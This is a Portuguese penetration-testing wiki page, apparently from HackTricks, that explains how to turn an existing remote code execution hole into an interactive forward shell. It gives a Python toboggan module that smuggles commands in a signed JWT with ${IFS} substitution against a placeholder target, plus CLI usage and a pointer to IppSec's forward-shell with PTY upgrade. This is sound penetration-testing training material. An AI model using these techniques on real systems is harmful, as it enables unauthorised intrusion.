# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Encaminhar shells por um canal RCE existente

{{#include ../banners/hacktricks-training.md}}


Quando o RCE está disponível, mas um reverse shell é bloqueado por um firewall, NAT ou filtragem de saída, um forward shell pelo canal RCE pode fornecer uma sessão seminterativa.<sup>[[1]](#references)</sup>

Uma ferramenta recomendada para esse fim é [toboggan](https://github.com/n3rada/toboggan.git), que transforma uma primitiva de execução de comandos em uma sessão interativa.<sup>[[1]](#references)</sup>

Para usar toboggan, crie um módulo Python adaptado ao contexto de RCE do sistema-alvo; a interface do módulo espera uma função `execute(command, timeout)` que retorne a saída do comando.<sup>[[1]](#references)</sup> Por exemplo, um módulo chamado `nix.py` poderia ser estruturado da seguinte forma:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Execute o módulo usando a forma atual da linha de comando do toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Isso inicia a sessão interativa. Para o backend integrado do Burp Suite, use `toboggan --request burp_request.xml`; para um backend wrapper de comandos, use `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Outra possibilidade é a implementação de forward shell do `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Você precisa modificar as seguintes partes:<sup>[[2]](#references)</sup>

- A URL do host vulnerável
- O prefixo e o sufixo do seu payload (se houver)
- A forma como o payload é enviado (cabeçalhos? dados? informações extras?)

Então, você pode **enviar comandos** ou usar o **comando `upgrade`** para obter um PTY completo; a implementação consulta a saída em intervalos aproximados de 1,3 segundo.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [trenó](https://github.com/n3rada/toboggan)
- [2] [shell reversa](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
